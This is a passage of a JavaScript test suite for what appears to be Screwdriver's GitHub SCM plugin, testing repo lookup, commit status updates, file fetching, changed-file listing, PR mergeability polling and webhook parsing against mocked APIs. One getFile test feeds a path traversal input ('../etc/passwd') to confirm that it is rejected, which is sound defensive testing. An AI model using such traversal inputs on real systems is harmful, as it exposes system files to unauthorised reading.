                    scmUri: 'github.com:23498:targetBranch:src/app/component',
                    token: 'sometoken'
                })
                .then(repoData => {
                    assert.deepEqual(repoData, {
                        branch: 'targetBranch',
                        host: 'github.com',
                        repo: 'models',
                        owner: 'screwdriver-cd',
                        rootDir: 'src/app/component',
                        privateRepo: false
                    });

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '23498' });
                });
        });

        it('rejects when github command fails', () => {
            const testError = new Error('githubError');

            githubMock.request.rejects(testError);

            return scm
                .lookupScmUri({
                    scmUri,
                    token: 'sometoken'
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    error => {
                        assert.deepEqual(error, testError);

                        assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '23498' });
                    }
                );
        });

        it('return 403 when scm settings is mismatch', () => {
            const scmHost = 'notmatching.com';
            const loginHost = 'github.com';

            return scm
                .lookupScmUri({
                    scmUri: `${scmHost}:1234`,
                    token: 'sometoken'
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    error => {
                        assert.strictEqual(
                            error.message,
                            `Pipeline's scmHost ${scmHost} does not match with user's scmHost ${loginHost}`
                        );
                        assert.strictEqual(error.statusCode, 403);
                    }
                );
        });

        it('reuses request-local cache entries', async () => {
            const testResponse = {
                full_name: 'screwdriver-cd/models',
                default_branch: 'master',
                private: false
            };
            const requestCache = new Map();

            githubMock.request.resolves({ data: testResponse });

            const first = await scm.withRequestCache(requestCache, () =>
                scm.lookupScmUri({
                    scmUri,
                    token: 'sometoken'
                })
            );
            const second = await scm.withRequestCache(requestCache, () =>
                scm.lookupScmUri({
                    scmUri,
                    token: 'sometoken'
                })
            );

            assert.deepEqual(first, second);
            assert.calledOnce(githubMock.request);
        });

        it('does not reuse request-local cache entries across scmRepo privateRepo values', async () => {
            const requestCache = new Map();
            const publicRepoConfig = {
                scmUri,
                scmRepo: {
                    name: 'screwdriver-cd/models',
                    branch: 'targetBranch',
                    privateRepo: false
                },
                token: 'sometoken'
            };
            const privateRepoConfig = {
                scmUri,
                scmRepo: {
                    name: 'screwdriver-cd/models',
                    branch: 'targetBranch',
                    privateRepo: true
                },
                token: 'sometoken'
            };

            const first = await scm.withRequestCache(requestCache, () => scm.lookupScmUri(publicRepoConfig));
            const second = await scm.withRequestCache(requestCache, () => scm.lookupScmUri(privateRepoConfig));

            assert.strictEqual(first.privateRepo, false);
            assert.strictEqual(second.privateRepo, true);
            assert.notCalled(githubMock.request);
        });
    });

    describe('updateCommitStatus', () => {
        const scmUri = 'github.com:14052:master';
        const data = {
            permissions: {
                admin: true,
                push: false,
                pull: false
            }
        };
        let config;

        beforeEach(() => {
            config = {
                scmUri,
                sha: 'ccc49349d3cffbd12ea9e3d41521480b4aa5de5f',
                buildStatus: 'SUCCESS',
                token: 'somerandomtoken',
                url: 'https://foo.bar',
                jobName: 'main',
                pipelineId: 675
            };

            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });
            githubMock.repos.createCommitStatus.resolves({ data });
        });

        it('promises to update commit status on success', () =>
            scm.updateCommitStatus(config).then(result => {
                assert.deepEqual(result, data);

                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '14052' });
                assert.calledWith(githubMock.repos.createCommitStatus, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    sha: config.sha,
                    state: 'success',
                    description: 'Everything looks good!',
                    context: 'Screwdriver/675/main',
                    target_url: 'https://foo.bar'
                });
            }));

        it('promises to update commit status on success when scmRepo is passed', () => {
            const configWithScmRepo = { ...config };

            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/screwdriver-cd/models/tree/branch',
                name: 'screwdriver-cd/models'
            };

            return scm.updateCommitStatus(configWithScmRepo).then(result => {
                assert.deepEqual(result, data);

                assert.notCalled(githubMock.request);
                assert.calledWith(githubMock.repos.createCommitStatus, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    sha: config.sha,
                    state: 'success',
                    description: 'Everything looks good!',
                    context: 'Screwdriver/675/main',
                    target_url: 'https://foo.bar'
                });
            });
        });

        it('promises to update commit status on pending', () => {
            config.buildStatus = 'PENDING';

            return scm.updateCommitStatus(config).then(result => {
                assert.deepEqual(result, data);

                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '14052' });
                assert.calledWith(githubMock.repos.createCommitStatus, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    sha: config.sha,
                    state: 'pending',
                    description: 'Parked it as Pending...',
                    context: 'Screwdriver/675/main',
                    target_url: 'https://foo.bar'
                });
            });
        });

        it('returns an error when update commit status to queued', () => {
            const errMsg = '"buildStatus" must be one of [PENDING, SUCCESS, FAILURE]';

            config.buildStatus = 'QUEUED';

            return scm
                .updateCommitStatus(config)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(error => {
                    assert.strictEqual(error.message, errMsg);
                });
        });

        it('promises to update commit status on success with custom context', () => {
            config.context = 'findbugs';
            config.description = '923 issues found. Previous count: 914 issues.';

            return scm.updateCommitStatus(config).then(result => {
                assert.deepEqual(result, data);

                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '14052' });
                assert.calledWith(githubMock.repos.createCommitStatus, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    sha: config.sha,
                    state: 'success',
                    description: '923 issues found. Previous count: 914 issues.',
                    context: 'Screwdriver/675/findbugs',
                    target_url: 'https://foo.bar'
                });
            });
        });

        it('sets context for PR when jobName passed in', () => {
            config.jobName = 'PR-15:test';

            return scm.updateCommitStatus(config).then(result => {
                assert.deepEqual(result, data);

                assert.calledWith(githubMock.repos.createCommitStatus, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    sha: config.sha,
                    state: 'success',
                    description: 'Everything looks good!',
                    context: 'Screwdriver/675/PR:test',
                    target_url: 'https://foo.bar'
                });
            });
        });

        it('sets context for regular job when jobName passed in', () => {
            config.jobName = 'main';

            return scm.updateCommitStatus(config).then(() => {
                assert.calledWith(githubMock.repos.createCommitStatus, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    sha: config.sha,
                    state: 'success',
                    description: 'Everything looks good!',
                    context: 'Screwdriver/675/main',
                    target_url: 'https://foo.bar'
                });
            });
        });

        it('promises to update commit status on failure', () => {
            config.buildStatus = 'FAILURE';

            return scm.updateCommitStatus(config).then(result => {
                assert.deepEqual(result, data);

                assert.calledWith(githubMock.repos.createCommitStatus, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    sha: config.sha,
                    state: 'failure',
                    description: 'Did not work as expected.',
                    context: 'Screwdriver/675/main',
                    target_url: 'https://foo.bar'
                });
            });
        });

        it('catches and discards Github errors when it has a 422 error code', () => {
            const errMsg = JSON.stringify({
                message: 'Validation Failed',
                errors: [
                    {
                        resource: 'Status',
                        code: 'custom',
                        message: 'This SHA and context has reached the maximum number of statuses.'
                    }
                ],
                // eslint-disable-next-line max-len
                documentation_url: 'https://developer.github.com/enterprise/2.10/v3/repos/statuses/#create-a-status'
            });
            const err = new Error(errMsg);

            err.status = 422;
            githubMock.repos.createCommitStatus.rejects(err);

            config.buildStatus = 'FAILURE';

            return scm
                .updateCommitStatus(config)
                .then(result => {
                    assert.deepEqual(result, undefined);
                    assert.calledWith(githubMock.repos.createCommitStatus, {
                        owner: 'screwdriver-cd',
                        repo: 'models',
                        sha: config.sha,
                        state: 'failure',
                        description: 'Did not work as expected.',
                        context: 'Screwdriver/675/main',
                        target_url: 'https://foo.bar'
                    });
                })
                .catch(() => {
                    assert(false, 'Error should be handled if error code is 422');
                });
        });

        it('returns an error when github command fails', () => {
            const err = new Error('githubError');

            err.status = 500;

            githubMock.repos.createCommitStatus.rejects(err);

            return scm
                .updateCommitStatus(config)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(error => {
                    assert.deepEqual(error, err);
                    assert.strictEqual(error.statusCode, 500);

                    assert.calledWith(githubMock.repos.createCommitStatus, {
                        owner: 'screwdriver-cd',
                        repo: 'models',
                        sha: config.sha,
                        state: 'success',
                        description: 'Everything looks good!',
                        context: 'Screwdriver/675/main',
                        target_url: 'https://foo.bar'
                    });
                    assert.strictEqual(scm.breaker.getTotalRequests(), 6);
                });
        });
    });

    describe('stats', () => {
        it('returns the correct stats', () => {
            const config = {
                scmUri: 'github.com:28476:master',
                sha: 'ccc49349d3cffbd12ea9e3d41521480b4aa5de5f',
                buildStatus: 'SUCCESS',
                token: 'somerandomtoken',
                url: 'https://foo.bar',
                jobName: 'main'
            };

            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });
            githubMock.repos.createCommitStatus.resolves({ data: {} });

            return scm.updateCommitStatus(config).then(() => {
                // Because averageTime isn't deterministic on how long it will take,
                // will need to check each value separately.
                const stats = scm.stats();

                assert.strictEqual(stats['github:github.com'].requests.total, 2);
                assert.strictEqual(stats['github:github.com'].requests.timeouts, 0);
                assert.strictEqual(stats['github:github.com'].requests.success, 2);
                assert.strictEqual(stats['github:github.com'].requests.failure, 0);
                assert.strictEqual(stats['github:github.com'].breaker.isClosed, true);
            });
        });
    });

    describe('getFile', () => {
        const scmUri = 'github.com:146:master';
        const content = `IyB3b3JrZmxvdzoKIyAgICAgLSBwdWJsaXNoCgpqb2JzOgogICAgbWFpbjoK\n
ICAgICAgICBpbWFnZTogbm9kZTo2CiAgICAgICAgc3RlcHM6CiAgICAgICAg\n
ICAgIC0gaW5zdGFsbDogbnBtIGluc3RhbGwKICAgICAgICAgICAgLSB0ZXN0\n
OiBucG0gdGVzdAoKICAgICMgcHVibGlzaDoKICAgICMgICAgIHN0ZXBzOgog\n
ICAgIyAgICAgICAgIGNvbmZpZ3VyZTogLi9zY3JpcHRzL2NvbmZpZ3VyZQog\n
ICAgIyAgICAgICAgIGluc3RhbGw6IG5wbSBpbnN0YWxsCiAgICAjICAgICAg\n
ICAgYnVtcDogbnBtIHJ1biBidW1wCiAgICAjICAgICAgICAgcHVibGlzaDog\n
bnBtIHB1Ymxpc2ggJiYgZ2l0IHB1c2ggb3JpZ2luIC0tdGFncyAtcQo=\n'`;
        const returnData = {
            type: 'file',
            content,
            encoding: 'base64'
        };
        const returnInvalidData = {
            type: 'notFile'
        };
        const expectedYaml = `# workflow:
#     - publish

jobs:
    main:
        image: node:6
        steps:
            - install: npm install
            - test: npm test

    # publish:
    #     steps:
    #         configure: ./scripts/configure
    #         install: npm install
    #         bump: npm run bump
    #         publish: npm publish && git push origin --tags -q
`;
        const config = {
            scmUri,
            path: 'screwdriver.yaml',
            token: 'somerandomtoken',
            ref: 'git@github.com:screwdriver-cd/models.git#pull/453/merge'
        };
        const configNoRef = {
            scmUri,
            path: 'screwdriver.yaml',
            token: 'somerandomtoken'
        };

        beforeEach(() => {
            githubMock.request.resolves({
                data: {
                    full_name: 'screwdriver-cd/models'
                }
            });
        });

        it('promises to get content when a ref is passed', () => {
            githubMock.repos.getContent.resolves({ data: returnData });

            return scm.getFile(config).then(data => {
                assert.deepEqual(data, expectedYaml);

                assert.calledWith(githubMock.repos.getContent, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    path: config.path,
                    ref: config.ref
                });
                // the repo-accessibility probe is 404-only; a successful getContent
                // must not cost an extra API call
                assert.notCalled(githubMock.repos.get);
            });
        });

        it('promises to get content without querying github when a ref and scmRepo is passed', () => {
            const configWithScmRepo = { ...config };

            githubMock.repos.getContent.resolves({ data: returnData });
            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/screwdriver-cd/models/tree/branch',
                name: 'screwdriver-cd/models'
            };

            return scm.getFile(configWithScmRepo).then(data => {
                assert.deepEqual(data, expectedYaml);

                assert.calledWith(githubMock.repos.getContent, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    path: config.path,
                    ref: config.ref
                });
                assert.notCalled(githubMock.request);
            });
        });

        it('promises to get content when a ref is not passed', () => {
            githubMock.repos.getContent.resolves({ data: returnData });

            return scm.getFile(configNoRef).then(data => {
                assert.deepEqual(data, expectedYaml);
                assert.calledWith(githubMock.repos.getContent, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    path: configNoRef.path,
                    ref: 'master'
                });
            });
        });

        it('reuses request-local cache entries', async () => {
            const requestCache = new Map();

            githubMock.repos.getContent.resolves({ data: returnData });

            const first = await scm.withRequestCache(requestCache, () => scm.getFile(config));
            const second = await scm.withRequestCache(requestCache, () => scm.getFile(config));

            assert.deepEqual(first, expectedYaml);
            assert.deepEqual(second, expectedYaml);
            assert.calledOnce(githubMock.request);
            assert.calledOnce(githubMock.repos.getContent);
        });

        it('promises to get content when rootDir exists', () => {
            githubMock.repos.getContent.resolves({ data: returnData });

            return scm
                .getFile({
                    scmUri: 'github.com:146:master:src/app/component',
                    path: 'screwdriver.yaml',
                    token: 'somerandomtoken'
                })
                .then(data => {
                    assert.deepEqual(data, expectedYaml);
                    assert.calledWith(githubMock.repos.getContent, {
                        owner: 'screwdriver-cd',
                        repo: 'models',
                        path: `src/app/component/${configNoRef.path}`,
                        ref: 'master'
                    });
                });
        });

        it('promises to get content when only full path is passed', () => {
            githubMock.repos.getContent.resolves({ data: returnData });

            return scm
                .getFile({
                    scmUri: 'github.com:146:master:src/app/component',
                    path: 'git@github.com:screwdriver-cd/scm-github.git:path/to/a/file.yaml',
                    token: 'somerandomtoken'
                })
                .then(data => {
                    assert.deepEqual(data, expectedYaml);
                    assert.calledWith(githubMock.repos.getContent, {
                        owner: 'screwdriver-cd',
                        repo: 'scm-github',
                        path: 'path/to/a/file.yaml',
                        ref: 'main'
                    });
                });
        });

        it('promises to get empty content when file is not found and the repo is confirmed accessible', () => {
            const err = new Error('githubError');

            err.status = 404;

            githubMock.repos.getContent.rejects(err);
            // repo itself is visible - confirms this 404 really means "no screwdriver.yaml"
            githubMock.repos.get.resolves({ data: { full_name: 'screwdriver-cd/models' } });

            return scm.getFile(config).then(data => {
                assert.deepEqual(data, '');

                assert.calledWith(githubMock.repos.getContent, {
                    owner: 'screwdriver-cd',
                    repo: 'models',
                    path: config.path,
                    ref: config.ref
                });
                assert.calledWith(githubMock.repos.get, {
                    owner: 'screwdriver-cd',
                    repo: 'models'
                });
            });
        });

        it('rethrows the original 404 when the repo itself is also unreachable', () => {
            const contentErr = new Error('githubError');
            const repoErr = new Error('repoError');

            contentErr.status = 404;
            repoErr.status = 404;

            githubMock.repos.getContent.rejects(contentErr);
            // the token can't see the repo at all - this 404 is an auth problem,
            // not "file doesn't exist"
            githubMock.repos.get.rejects(repoErr);

            return scm.getFile(config).then(
                () => {
                    assert.fail('This should not fail the test');
                },
                error => {
                    // the original getContent error propagates, not the probe's own error
                    assert.strictEqual(error, contentErr);
                    assert.calledWith(githubMock.repos.get, {
                        owner: 'screwdriver-cd',
                        repo: 'models'
                    });
                }
            );
        });

        it('returns error when path is not a file', () => {
            const expectedErrorMessage = 'Path (screwdriver.yaml) does not point to file';

            githubMock.repos.getContent.resolves({ data: returnInvalidData });

            return scm.getFile(config).then(
                () => {
                    assert.fail('This should not fail the test');
                },
                err => {
                    assert.strictEqual(err.message, expectedErrorMessage);
                    assert.strictEqual(err.statusCode, 500);

                    assert.calledWith(githubMock.repos.getContent, {
                        owner: 'screwdriver-cd',
                        repo: 'models',
                        path: config.path,
                        ref: config.ref
                    });
                }
            );
        });

        it('returns an error when github command fails', () => {
            const err = new Error('githubError');

            err.status = 403;

            githubMock.repos.getContent.rejects(err);

            return scm
                .getFile(config)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(error => {
                    assert.calledWith(githubMock.repos.getContent, {
                        owner: 'screwdriver-cd',
                        repo: 'models',
                        path: config.path,
                        ref: config.ref
                    });

                    assert.deepEqual(error, err);
                    assert.strictEqual(scm.breaker.getTotalRequests(), 2);
                    assert.strictEqual(error.statusCode, 403);
                });
        });

        it('rejects getFile when the path contains traversal segments', () => {
            return scm
                .getFile({
                    scmUri: 'github.com:123456:master',
                    path: '../etc/passwd',
                    token: 'fake-token'
                })
                .then(
                    () => assert.fail('expected getFile to reject'),
                    err => {
                        assert.match(err.message, /Path traversal detected/);
                        assert.equal(err.statusCode, 400);
                    }
                );
        });
    });

    describe('_getRepoInfo', () => {
        const scmInfo = {
            owner: 'owner-getRepoInfo',
            repo: 'repo-getRepoInfo',
            host: 'host-getRepoInfo',
            branch: 'branch-getRepoInfo'
        };
        const token = 'token-getRepoInfo';
        const checkoutUrl = 'url-getRepoInfo';

        it('returns repository id and default branch', () => {
            const repositoryInfo = {
                repoId: 1234,
                defaultBranch: 'test-branch'
            };

            githubMock.repos.get.resolves({
                data: {
                    id: repositoryInfo.repoId,
                    default_branch: repositoryInfo.defaultBranch
                }
            });

            return scm._getRepoInfo(scmInfo, token, checkoutUrl).then(result => {
                assert.calledWith(githubMock.repos.get, scmInfo);
                assert.deepEqual(result, repositoryInfo);
            });
        });

        it('throws 404 error when scm does not exit', () => {
            const error = new Error();

            error.status = 404;
            githubMock.repos.get.rejects(error);

            return scm
                ._getRepoInfo(scmInfo, token, checkoutUrl)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(err => {
                    assert.strictEqual(err.message, `Cannot find repository ${checkoutUrl}`);
                    assert.strictEqual(err.statusCode, 404);
                });
        });

        it('throws 500 error when scm throws error', () => {
            const error = new Error('error message');

            error.status = 500;
            githubMock.repos.get.rejects(error);

            return scm
                ._getRepoInfo(scmInfo, token, checkoutUrl)
                .then(() => {
                    assert.fail('This should not fail the test');
                })
                .catch(err => {
                    assert.strictEqual(err.message, 'error message');
                    assert.strictEqual(err.statusCode, 500);
                });
        });
    });

    describe('getChangedFiles', () => {
        let type;
        const token = 'tokenforgetchangedfiles';

        it('returns changed files for a push event payload', () => {
            type = 'repo';

            return scm
                .getChangedFiles({
                    type,
                    token,
                    webhookConfig: testWebhookConfigPush
                })
                .then(result => {
                    assert.deepEqual(result, ['README.md', 'package.json', 'screwdriver.yaml']);
                });
        });

        it('returns changed files for any given pr', () => {
            githubMock.paginate.resolves(testPrFiles);
            githubMock.request.resolves({ data: { full_name: 'iAm/theCaptain' } });
            githubMock.pulls.get.resolves({ data: testPrGet });

            return scm
                .getChangedFiles({
                    type: 'pr',
                    token,
                    webhookConfig: null,
                    scmUri: 'github.com:28476:master',
                    prNum: 1
                })
                .then(result => {
                    assert.deepEqual(result, ['README.md', 'folder/folder2/hi']);
                });
        });

        it('returns changed files for any given pr when scmRepo is passed', () => {
            githubMock.paginate.resolves(testPrFiles);
            githubMock.request.resolves({ data: { full_name: 'iAm/theCaptain' } });
            githubMock.pulls.get.resolves({ data: testPrGet });

            return scm
                .getChangedFiles({
                    type: 'pr',
                    token,
                    webhookConfig: null,
                    scmUri: 'github.com:28476:master',
                    prNum: 1,
                    scmRepo: {
                        branch: 'branch',
                        url: 'https://github.com/iAm/theCaptain/tree/branch',
                        name: 'iAm/theCaptain'
                    }
                })
                .then(result => {
                    assert.deepEqual(result, ['README.md', 'folder/folder2/hi']);
                    assert.notCalled(githubMock.request);
                });
        });

        it('returns empty array for an event payload that is not type repo or pr', () => {
            type = 'ping';

            return scm
                .getChangedFiles({
                    type,
                    token,
                    webhookConfig: testWebhookConfigOpen
                })
                .then(result => {
                    assert.deepEqual(result, []);
                });
        });

        it('returns empty array for an event payload which does not have changed files', () => {
            type = 'repo';

            return scm
                .getChangedFiles({
                    type,
                    token,
                    webhookConfig: testWebhookConfigPushBadHead
                })
                .then(result => {
                    assert.deepEqual(result, []);
                });
        });

        it('increases breaker timeout for PRs with more than 100 files', () => {
            // Mock PR info with 250 files (3 pages, timeout should be 3x)
            const prInfoWith250Files = {
                data: {
                    ...testPrGet.data,
                    changed_files: 250
                }
            };

            const files = Array.from({ length: 250 }, (_, i) => ({
                filename: `file${i + 1}.js`,
                status: 'modified'
            }));

            githubMock.request.resolves({ data: { full_name: 'iAm/theCaptain' } });
            // Mock pulls.get to handle multiple calls
            githubMock.pulls.get
                .onFirstCall()
                .resolves({ data: testPrGetNullMergeable })
                .onSecondCall()
                .resolves({ data: testPrGet })
                .onCall(2)
                .resolves(prInfoWith250Files);

            githubMock.paginate.resolves(files);

            return scm
                .getChangedFiles({
                    type: 'pr',
                    token,
                    webhookConfig: null,
                    scmUri: 'github.com:28476:master',
                    prNum: 1
                })
                .then(result => {
                    assert.equal(result.length, 250);
                    assert.equal(githubMock.paginate.callCount, 1);
                });
        });

        [
            {
                description: 'uses the pre-cap timeout at the 1000-file cap boundary',
                changedFiles: 1000,
                expectedMultiplier: 10
            },
            {
                description: 'caps the breaker timeout for PRs with more than 1000 files',
                changedFiles: 5000,
                expectedMultiplier: 50
            }
        ].forEach(({ description, changedFiles, expectedMultiplier }) => {
            it(description, () => {
                const breakerSpy = sinon.spy(scm, '_createBreakerWithTimeout');
                const prInfoWithFiles = {
                    data: {
                        ...testPrGet.data,
                        changed_files: changedFiles
                    }
                };

                githubMock.request.resolves({ data: { full_name: 'iAm/theCaptain' } });
                githubMock.pulls.get
                    .onFirstCall()
                    .resolves({ data: testPrGetNullMergeable })
                    .onSecondCall()
                    .resolves({ data: testPrGet })
                    .onCall(2)
                    .resolves(prInfoWithFiles);

                githubMock.paginate.resolves([]);

                return scm
                    .getChangedFiles({
                        type: 'pr',
                        token,
                        webhookConfig: null,
                        scmUri: 'github.com:28476:master',
                        prNum: 1
                    })
                    .then(() => {
                        assert.calledWith(breakerSpy, expectedMultiplier);

                        const createdBreaker = breakerSpy.returnValues[0];

                        // Both cases resolve to the same capped timeout: 10 is the cap boundary
                        // (uncapped-equivalent), 50 is above it and clamped down to the same value.
                        assert.strictEqual(createdBreaker.breakerOptions.timeout, 100000);
                    });
            });
        });
    });

    describe('waitPrMergeability', () => {
        const token = 'tokenforgetchangedfiles';
        const testResponse = {
            full_name: 'screwdriver-cd/models'
        };

        it('returns mergeable when polling succeeded on first time', () => {
            githubMock.request.resolves({ data: testResponse });
            githubMock.pulls.get.resolves({ data: testPrGet });

            return scm
                .waitPrMergeability(
                    {
                        token,
                        scmUri: 'github.com:28476:master',
                        prNum: 1
                    },
                    0
                )
                .then(result => {
                    assert.deepEqual(result, {
                        success: true,
                        pullRequestInfo: {
                            baseBranch: 'master',
                            createTime: '2011-01-26T19:01:12Z',
                            mergeable: true,
                            name: 'PR-1',
                            prBranchName: 'new-topic',
                            prSource: 'branch',
                            ref: 'pull/1/merge',
                            sha: '6dcb09b5b57875f334f61aebed695e2e4193db5e',
                            title: 'new-feature',
                            url: 'https://github.com/octocat/Hello-World/pull/1',
                            userProfile: 'https://github.com/octocat',
                            username: 'octocat'
                        }
                    });
                });
        });

        it('returns mergeable when polling succeded on second time', () => {
            githubMock.request.resolves({ data: testResponse });
            githubMock.pulls.get.onFirstCall().resolves({ data: testPrGetNullMergeable });
            githubMock.pulls.get.resolves({ data: testPrGet });

            return scm
                .waitPrMergeability(
                    {
                        token,
                        scmUri: 'github.com:28476:master',
                        prNum: 1
                    },
                    0
                )
                .then(result => {
                    assert.deepEqual(result, {
                        success: true,
                        pullRequestInfo: {
                            baseBranch: 'master',
                            createTime: '2011-01-26T19:01:12Z',
                            mergeable: true,
                            name: 'PR-1',
                            prBranchName: 'new-topic',
                            prSource: 'branch',
                            ref: 'pull/1/merge',
                            sha: '6dcb09b5b57875f334f61aebed695e2e4193db5e',
                            title: 'new-feature',
                            url: 'https://github.com/octocat/Hello-World/pull/1',
                            userProfile: 'https://github.com/octocat',
                            username: 'octocat'
                        }
                    });
                });
        });

        it('returns mergeable when polling succeded on second time when scmRepo is passed', () => {
            githubMock.request.resolves({ data: testResponse });
            githubMock.pulls.get.onFirstCall().resolves({ data: testPrGetNullMergeable });
            githubMock.pulls.get.resolves({ data: testPrGet });

            return scm
                .waitPrMergeability(
                    {
                        token,
                        scmUri: 'github.com:28476:master',
                        prNum: 1,
                        scmRepo: {
                            branch: 'branch',
                            url: 'https://github.com/octocat/Hello-World/tree/branch',
                            name: 'octocat/Hello-World'
                        }
                    },
                    0
                )
                .then(result => {
                    assert.deepEqual(result, {
                        success: true,
                        pullRequestInfo: {
                            baseBranch: 'master',
                            createTime: '2011-01-26T19:01:12Z',
                            mergeable: true,
                            name: 'PR-1',
                            prBranchName: 'new-topic',
                            prSource: 'branch',
                            ref: 'pull/1/merge',
                            sha: '6dcb09b5b57875f334f61aebed695e2e4193db5e',
                            title: 'new-feature',
                            url: 'https://github.com/octocat/Hello-World/pull/1',
                            userProfile: 'https://github.com/octocat',
                            username: 'octocat'
                        }
                    });
                });
        });

        it('returns undefined when polling never succeeded', () => {
            githubMock.request.resolves({ data: testResponse });
            githubMock.pulls.get.resolves({ data: testPrGetNullMergeable });

            return scm
                .waitPrMergeability(
                    {
                        token,
                        scmUri: 'github.com:28476:master',
                        prNum: 1
                    },
                    0
                )
                .then(result => {
                    assert.deepEqual(result, {
                        success: false,
                        pullRequestInfo: {
                            baseBranch: 'master',
                            createTime: '2011-01-26T19:01:12Z',
                            mergeable: null,
                            name: 'PR-1',
                            prBranchName: 'new-topic',
                            prSource: 'branch',
                            ref: 'pull/1/merge',
                            sha: '6dcb09b5b57875f334f61aebed695e2e4193db5e',
                            title: 'new-feature',
                            url: 'https://github.com/octocat/Hello-World/pull/1',
                            userProfile: 'https://github.com/octocat',
                            username: 'octocat'
                        }
                    });
                });
        });
    });

    describe('parseHook', () => {
        let commonPullRequestParse;
        let testHeaders;

        beforeEach(() => {
            commonPullRequestParse = {
                branch: 'master',
                checkoutUrl: 'git@github.com:baxterthehacker/public-repo.git',
                prNum: 1,
                prRef: 'pull/1/merge',
                ref: 'pull/1/merge',
                prTitle: 'Update the README with new information',
                sha: '0d1a26e67d8f5eaf1f6ba5c57fc3c7d91ac0fd1c',
                prSource: 'branch',
                type: 'pr',
                username: 'baxterthehacker2',
                hookId: '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29',
                scmContext: 'github:github.com',
                prMerged: false
            };

            testHeaders = {
                'x-hub-signature': 'sha1=28b327e936e52b6ffb6014d3e1d7372a74d82992',
                'x-github-event': 'pull_request',
                'x-github-delivery': '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29'
            };
        });

        it('parses a payload for a push event payload', () => {
            testHeaders['x-github-event'] = 'push';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadPush)).then(result => {
                assert.deepEqual(result, {
                    action: 'push',
                    branch: 'master',
                    checkoutUrl: 'git@github.com:baxterthehacker/public-repo.git',
                    sha: '0d1a26e67d8f5eaf1f6ba5c57fc3c7d91ac0fd1c',
                    type: 'repo',
                    username: 'baxterthehacker2',
                    commitAuthors: ['baxterthehacker'],
                    lastCommitMessage: 'lastcommitmessage',
                    hookId: '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29',
                    scmContext: 'github:github.com',
                    ref: 'refs/heads/master',
                    addedFiles: ['README.md'],
                    modifiedFiles: ['README.md', 'package.json'],
                    removedFiles: ['screwdriver.yaml']
                });
            });
        });

        it('parses a payload for a push event payload with Control characters', () => {
            const payload = { ...testPayloadPush };

            payload.commits = [...payload.commits];
            payload.commits[0] = { ...payload.commits[0] };
            payload.commits[0].message = '\u001F';
            const payloadText = JSON.stringify(payload).replace('\\u001f', '\\u001F');
            const headers = {
                ...testHeaders,
                'x-github-event': 'push',
                'x-hub-signature': `sha1=${crypto.createHmac('sha1', 'somesecret').update(payloadText).digest('hex')}`
            };

            return scm.parseHook(headers, payloadText);
        });

        it('parses a payload for a pull request event from github enterprise cloud', () => {
            testHeaders['x-hub-signature'] = 'sha1=2918c043a3550c7e455cf2b028832746cb0ff777';
            const scmGHEC = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'defghijk',
                gheCloud: true,
                gheCloudSlug: 'ghec-slug',
                gheCloudCookie: 'github-example-github.com',
                gheCloudContext: 'github:example.github.com',
                secret: 'somesecret'
            });

            return scmGHEC.parseHook(testHeaders, JSON.stringify(testPrOpenedEnterpriseCloud)).then(result => {
                assert.deepEqual(result, {
                    ...commonPullRequestParse,
                    action: 'opened',
                    scmContext: 'github:example.github.com'
                });
            });
        });

        it('parses a payload for a delete event payload', () => {
            testHeaders['x-github-event'] = 'push';
            testHeaders['x-hub-signature'] = 'sha1=f2589b49939e662188aed20967779a3e500149af';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadPushDeleted)).then(result => {
                assert.equal(result, null);
            });
        });

        it('parses a payload for a release event payload', () => {
            testHeaders['x-github-event'] = 'release';
            testHeaders['x-hub-signature'] = 'sha1=bb5a13e806648dcd8910a4fdbe07f7ed943cb45a';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadRelease)).then(result => {
                assert.deepEqual(result, {
                    action: 'release',
                    branch: 'master',
                    checkoutUrl: 'git@github.com:Codertocat/Hello-World.git',
                    type: 'repo',
                    username: 'Codertocat',
                    hookId: '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29',
                    scmContext: 'github:github.com',
                    ref: '0.0.1',
                    releaseId: '11248810',
                    releaseName: '',
                    releaseAuthor: 'Codertocat'
                });
            });
        });

        it('resolves null for a release event payload with an unsupported action', () => {
            testHeaders['x-github-event'] = 'release';
            testHeaders['x-hub-signature'] = 'sha1=0ecd27db793b3a4129705c5314d8511c5d90e33e';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadReleaseBadAction)).then(result => {
                assert.isNull(result);
            });
        });

        it('parses a payload for a tag event payload', () => {
            testHeaders['x-github-event'] = 'create';
            testHeaders['x-hub-signature'] = 'sha1=bd5a3a851e9333d871daeaa61b03a742b700addf';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadTag)).then(result => {
                assert.deepEqual(result, {
                    action: 'tag',
                    branch: 'master',
                    checkoutUrl: 'git@github.com:Codertocat/Hello-World.git',
